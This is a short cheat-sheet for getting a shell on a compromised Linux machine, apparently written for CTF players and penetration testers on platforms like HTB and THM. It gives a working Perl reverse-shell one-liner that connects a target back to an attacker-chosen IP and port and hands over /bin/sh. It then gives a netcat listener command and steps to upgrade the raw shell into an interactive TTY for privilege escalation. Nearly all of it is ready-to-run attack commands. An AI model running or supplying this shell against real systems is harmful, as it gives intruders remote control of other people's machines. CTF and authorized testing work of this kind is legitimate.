# Perl Reverse Shell

Use this reverse shell in CTFs or authorized ethical hacking engagements only.

Perl is installed on nearly every Linux box, so this is a reliable fallback when Python is missing.

## Usage
Fill in your local IP (tun0 on HTB/THM) and port, then run the one-liner on the target.

```perl
perl -e 'use Socket;$i="IP";$p=PORT;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
```

Start a netcat listener on any available port.

```bash
nc -lvnp PORT
```

## Stabilization
Turn the raw shell into an interactive TTY. Run these in order.

1. Spawn a pty on the target. If Python is missing, fall back to `script -qc /bin/bash /dev/null`.

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

2. Background it with Ctrl+Z. On your local box, drop into raw mode and foreground it, then press Enter twice.

```bash
stty raw -echo; fg
```

3. Set the terminal type and size. Read your real values with `stty -a` in a separate local terminal.

```bash
export TERM=xterm
stty rows <ROWS> cols <COLS>
```

You now have a stable shell ready for enumeration and privilege escalation.
